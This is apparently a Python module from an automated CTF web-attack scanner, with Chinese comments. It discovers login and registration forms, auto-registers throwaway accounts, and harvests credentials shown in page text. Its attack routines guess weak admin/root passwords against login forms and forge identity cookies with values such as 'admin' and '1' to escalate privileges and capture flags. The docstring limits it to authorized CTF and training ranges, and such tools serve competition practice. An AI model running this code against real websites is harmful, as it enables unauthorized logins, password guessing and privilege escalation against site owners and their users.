# -*- coding: utf-8 -*-
"""模块: 认证流 (AuthScanner)。

登录墙靶面的通用前置: 发现 注册/登录 表单 → 生成随机凭据注册 → 登录 →
会话 cookie 回写 cfg.cookie(新线程的 Session 初始化都会带上),
后续模块即可看到认证后的攻击面(个人中心/资料修改/订单页等)。

识别全部基于词面特征, 与具体题目无关:
  表单来源: 首页+页内同源链接(深度1) + 常见认证路径直探(/register.php 等,
            很多靶机首页根本不挂注册入口链接)
  分类: action 命中 注册/登录 词优先; action 不含信息(如 index.php)时
        用所在页面词兜底; 必须含密码系字段; 带验证码字段则放弃
  字段填充按名字给合理值(用户名/密码/邮箱/手机号/确认密码/其余=1),
  hidden 原值保留(CSRF token 随表单提交)
凭据随机生成(user+6hex / 10位字母数字), 避开"用户已存在"类冲突;
注册→登录失败时换一组凭据整轮重试一次(注册即登录的流也覆盖)。
用户自带 cookie(-c) 时视为手工管理会话, 跳过自动认证。
仅用于授权 CTF 比赛 / 教育练习靶场。
"""

from __future__ import annotations

import random
import re
from typing import Dict, List, Optional, Tuple
from urllib.parse import urljoin, urlparse

import requests

from ..ctx import Ctx
from ..htmlparse import Form, parse_forms

REGISTER_WORDS = re.compile(r"register|signup|sign[-_]?up|zhuce|join|注册", re.I)
LOGIN_WORDS = re.compile(r"login|signin|sign[-_]?in|denglu|登录", re.I)
CAPTCHA_WORDS = re.compile(r"captcha|vcode|verif|checkcode|imgcode|seccode|验证码", re.I)
USER_FIELD_RE = re.compile(
    r"^(user|username|user_name|uname|name|account|acct|nick|nickname)$", re.I)
PASS_FIELD_RE = re.compile(r"pass|pwd|psw|pin|secret", re.I)
EMAIL_FIELD_RE = re.compile(r"e[-_]?mail|mail$", re.I)
URL_FIELD_RE = re.compile(r"blog|url|link|site|home|web|page", re.I)
PHONE_FIELD_RE = re.compile(r"phone|tel|mobile|手机", re.I)
FAIL_WORDS = re.compile(
    r"已存在|已经存在|exists|taken|失败|错误|error|invalid|not\s+valid|"
    r"incorrect|wrong|fail|duplicated|captcha|验证码", re.I)
LINK_RE = re.compile(r'href\s*=\s*["\']([^"\'#]+)["\']', re.I)

# 身份类 cookie 名(排除会话/令牌噪声): 应用把身份放客户端 cookie 回读
IDENT_COOKIE_RE = re.compile(
    r"user|uid|role|admin|auth|nick|name|login|acct|member|level|group", re.I)
SESSION_NOISE_RE = re.compile(r"sess|csrf|token|captcha", re.I)
PRIV_VALUES = ["admin", "administrator", "root", "1", "0", "true"]
# 页面明文披露的凭据对: "found the account cookie / monster" 一类
CREDS_HINT_RE = re.compile(
    r"(?:account|user(?:name)?|login|credential|账号|用户名)"
    r"[^.\n]{0,40}?([\w.-]{2,24})\s*/\s*([\w.-]{2,24})", re.I)

# 常见认证入口(很多靶机首页不挂注册链接, 只能直探)
AUTH_PATHS = [
    "/register.php", "/register.html", "/register", "/regist.php",
    "/signup", "/signup.php", "/login.php", "/login.html", "/login",
    "/user/login", "/admin/login.php",
]


def gen_creds() -> Tuple[str, str]:
    """随机凭据: user+6hex(10字符) / 10位字母数字, 常见 3..16 长度限制内。"""
    user = "user%06x" % random.randrange(1 << 24)
    pwd = "".join(random.choices(
        "abcdefghjkmnpqrstuvwxyzABCDEFGHJKLMNPQRSTUVWXYZ23456789", k=10))
    return user, pwd


def fill_fields(form: Form, user: str, pwd: str) -> Dict[str, str]:
    """按字段名给合理值; hidden 原值保留(CSRF token 等随表单提交)。"""
    out: Dict[str, str] = {}
    for k, v in form.fields.items():
        if v:                        # hidden/默认值已有 → 原样带
            out[k] = user if USER_FIELD_RE.match(k) else v
        elif USER_FIELD_RE.match(k):
            out[k] = user
        elif EMAIL_FIELD_RE.search(k):
            out[k] = "a%s@b.cc" % random.randrange(1000, 9999)
        elif URL_FIELD_RE.search(k):
            out[k] = "http://a%d.cc" % random.randrange(100, 999)   # 会被校验的链接位
        elif PHONE_FIELD_RE.search(k):
            out[k] = "138%08d" % random.randrange(1 << 32)
        elif PASS_FIELD_RE.search(k):
            out[k] = pwd             # 含确认密码(confirm_password 等)
        else:
            out[k] = "1"
    return out


class AuthScanner:
    name = "auth"
    label = "认证流"

    def __init__(self, ctx: Ctx):
        self.ctx = ctx
        self.log = ctx.log
        self.cfg = ctx.cfg

    # ---------- 表单发现 ----------
    def _pages(self) -> List[Tuple[str, str]]:
        """首页 + 页内同源链接(深度1) + 常见认证路径, 返回 (url, html)。"""
        out: List[Tuple[str, str]] = []
        seen = set()
        home = self.ctx.cached(self.cfg.url)
        home_html = (home.text if home is not None else "") or ""
        out.append((self.cfg.url, home_html))
        seen.add(self.cfg.url)
        origin = urlparse(self.cfg.url)
        todo = [urljoin(self.cfg.url, href)
                for href in LINK_RE.findall(home_html)[:16]]
        todo += [urljoin(self.cfg.url, p) for p in AUTH_PATHS]
        for u in todo:
            if u in seen:
                continue
            seen.add(u)
            p = urlparse(u)
            if p.scheme not in ("http", "https") or p.netloc != origin.netloc:
                continue
            try:
                r = self.ctx.get(u)
            except requests.RequestException:
                continue
            if r is not None and r.status_code == 200:
                out.append((u, r.text or ""))
        return out

    @staticmethod
    def _has_password(form: Form) -> bool:
        return any(PASS_FIELD_RE.search(k) for k in form.fields)

    @staticmethod
    def _has_captcha(form: Form) -> bool:
        return any(CAPTCHA_WORDS.search(k) for k in form.fields)

    def _pick(self) -> Tuple[Optional[Form], Optional[Form]]:
        """(注册表单, 登录表单); action 词优先, 页面词兜底, 验证码放弃。
        页面清单走 _pages_cache(_disclosed_creds 同源), 一轮 run 只抓一遍。"""
        pages = getattr(self, "_pages_cache", None)
        if pages is None:
            pages = self._pages_cache = self._pages()
        reg_act = reg_page = login_act = login_page = None
        for page_url, html in pages:
            for f in parse_forms(html, page_url):
                if not self._has_password(f) or self._has_captcha(f):
                    continue
                action = f.action or ""
                if REGISTER_WORDS.search(action) and reg_act is None:
                    reg_act = f
                elif LOGIN_WORDS.search(action) and login_act is None:
                    login_act = f
                elif not REGISTER_WORDS.search(action) and \
                        not LOGIN_WORDS.search(action):
                    # action 无信息(空/index.php 之类) → URL 词优先, 页面
                    # 正文词兜底: 登录页导航常带 register 链接, 只看正文
                    # 会把登录表单误判成注册
                    if REGISTER_WORDS.search(page_url) and reg_page is None:
                        reg_page = f
                    elif LOGIN_WORDS.search(page_url) and login_page is None:
                        login_page = f
                    elif REGISTER_WORDS.search(html) and reg_page is None:
                        reg_page = f
                    elif LOGIN_WORDS.search(html) and login_page is None:
                        login_page = f
        return (reg_act or reg_page, login_act or login_page)

    # ---------- 主流程 ----------

    # 常见管理用户 × 极弱口令(单一攻击点: 弱口令认证)——只打 Top 密码,
    # 不做爆破; 命中即完成认证流
    WEAK_USERS = ("admin", "root", "test", "guest", "user")
    WEAK_PWDS = ("123", "admin", "password", "123456", "admin123",
                 "12345678", "root", "1234", "888888", "666666")

    def _weak_creds(self, login) -> bool:
        """注册流全败后的弱口令兜底(单一攻击点: 弱口令认证)。

        只认正向信号: 响应出 flag 或跳转离开登录页, 单纯"无拒绝词"
        不算成功(很多失败页也是 200 空白)。"""
        from ..flags import find_flags
        action = urljoin(login.page_url or self.cfg.url, login.action or "")
        for u in self.WEAK_USERS:
            for pw in self.WEAK_PWDS:
                if self.ctx.stopped:
                    return False
                r = self._submit(login, u, pw)
                if r is None:
                    continue
                text = r.text or ""
                if find_flags(text, self.cfg.flag_policy):
                    for f in find_flags(text, self.cfg.flag_policy):
                        self.ctx.add_flag(f, f"弱口令登录 {u}")
                    self._finish(u, pw, login)
                    return True
                hist = getattr(r, "history", None) or []
                final = getattr(r, "url", "") or action
                if hist and not final.startswith(action):
                    self.log.ok(f"弱口令命中(跳转离开登录页): {u}/{pw}")
                    self._finish(u, pw, login)
                    return True
                if not hist and r.status_code == 200 and                         not FAIL_WORDS.search(text) and                         self._looks_logged_in(text):
                    self.log.ok(f"弱口令命中: {u}/{pw}")
                    self._finish(u, pw, login)
                    return True
        return False

    @staticmethod
    def _looks_logged_in(text: str) -> bool:
        """登录成功页特征: 欢迎/logout/用户名回显(比无拒绝词更强)。"""
        return bool(re.search(r"logout|sign\s*out|退出|欢迎|welcome",
                              text or "", re.I))

    def run(self) -> None:
        if self.cfg.cookie:
            self.log.detail("已带手工 cookie, 跳过自动认证")
            return
        self._pages_cache = None
        reg, login = self._pick()
        if login is None:
            self.log.detail("未发现登录表单")
            return
        if reg is not None:
            for _attempt in range(2):
                user, pwd = gen_creds()
                r = self._submit(reg, user, pwd)
                if r is None or FAIL_WORDS.search(r.text or ""):
                    self.log.detail(f"注册未成功({user}), 换凭据重试")
                    continue
                r2 = self._submit(login, user, pwd)
                if r2 is not None and not FAIL_WORDS.search(r2.text or ""):
                    self._finish(user, pwd, login)
                    return
                # 注册即登录流: 注册成功后直接访问登录页看是否已带会话
                check = self._fetch(login)
                if check is not None and not self._looks_login_page(check.text or ""):
                    self._finish(user, pwd, login)
                    return
                self.log.detail(f"登录未成功({user}), 换凭据整轮重试")
            self.log.detail("自动注册登录未成功")
            if self._weak_creds(login):
                return
            return
        # 无注册表单: 页面明文披露的凭据对(account X / Y 这类)直接试登录
        for user, pwd in self._disclosed_creds():
            r2 = self._submit(login, user, pwd)
            if r2 is not None and not FAIL_WORDS.search(r2.text or ""):
                self.log.ok(f"页内披露凭据命中: {user}/{pwd}")
                self._finish(user, pwd, login)
                return
        if self._weak_creds(login):
            return
        self.log.detail("无注册表单且披露凭据/弱口令未命中")

    def _disclosed_creds(self) -> List[Tuple[str, str]]:
        """页面文本里明文给的凭据对: "found the account X / Y" 一类。"""
        out: List[Tuple[str, str]] = []
        if getattr(self, "_pages_cache", None) is None:
            self._pages_cache = self._pages()
        for _url, html in self._pages_cache:
            plain = re.sub(r"<[^>]+>", " ", html)
            for m in CREDS_HINT_RE.finditer(plain):
                pair = (m.group(1), m.group(2))
                if pair not in out:
                    out.append(pair)
        return out[:4]

    def _fetch(self, form: Form):
        try:
            return self.ctx.get(self._action(form))
        except requests.RequestException:
            return None

    def _action(self, form: Form) -> str:
        return urljoin(form.page_url or self.cfg.url, form.action or "")

    def _submit(self, form: Form, user: str, pwd: str):
        data = fill_fields(form, user, pwd)
        action = self._action(form)
        try:
            if (form.method or "POST").upper() == "GET":
                return self.ctx.get(action, params=data)
            return self.ctx.post(action, data=data)
        except requests.RequestException:
            return None

    @staticmethod
    def _looks_login_page(text: str) -> bool:
        return bool(LOGIN_WORDS.search(text) or
                    re.search(r'type\s*=\s*["\']?password', text, re.I))

    def _finish(self, user: str, pwd: str, login: Form) -> None:
        """会话 cookie 回写 cfg.cookie: 主线程 session 已带, 新线程靠这份初始化。"""
        jar = self.ctx.http.jar()
        if jar:
            merged = "; ".join(f"{k}={v}" for k, v in jar.items())
            if self.cfg.cookie:
                merged += "; " + self.cfg.cookie
            self.cfg.cookie = merged
        # 登录页复检: 表单消失/跳走 = 会话确实生效
        check = self._fetch(login)
        confirmed = (check is not None
                     and not self._looks_login_page(check.text or ""))
        self.ctx.add_finding(
            self.label, "auth",
            f"自动注册登录{'确认' if confirmed else '尝试'}成功: {user}/{pwd}"
            + (f" (cookie: {', '.join(f'{k}={v}' for k, v in jar.items())})"
               if jar else ""))
        if jar:
            self._escalate_identity(jar, login)

    # ---------- cookie 身份伪造 ----------
    def _escalate_identity(self, jar: Dict[str, str], login: Form) -> None:
        """身份类 cookie 回读型应用: 登录后服务端把 username/userid 落在
        客户端 cookie 里并据其判定身份 → 用 admin/root/1 等特权值回放。"""
        from ..flags import find_flags
        target = self._action(login)
        n = 0
        for name, orig in list(jar.items()):
            if SESSION_NOISE_RE.search(name) or not IDENT_COOKIE_RE.search(name):
                continue
            for v in PRIV_VALUES:
                if v == orig or n >= 20 or self.ctx.stopped:
                    continue
                n += 1
                self.ctx.http.set_cookie(name, v)   # cookies= 参数盖不掉会话 jar
                try:
                    r = self.ctx.get(target)
                except requests.RequestException:
                    continue
                if r is None:
                    continue
                text = r.text or ""
                self.ctx.feed(text, f"身份cookie回放 {name}={v}")
                found = find_flags(text, self.cfg.flag_policy)
                if found:
                    for f in found:
                        self.ctx.add_flag(f, f"cookie 身份伪造 {name}={v}")
                    self.ctx.add_finding(
                        self.label, "flag",
                        f"cookie 身份伪造出 flag: {name}={v} @ {target}",
                        payload=f"Cookie: {name}={v}")
                    return
            # 未命中: 恢复原值, 别让特权值污染后续模块的会话
            self.ctx.http.set_cookie(name, orig)
            try:
                self.ctx.get(target)
            except requests.RequestException:
                pass
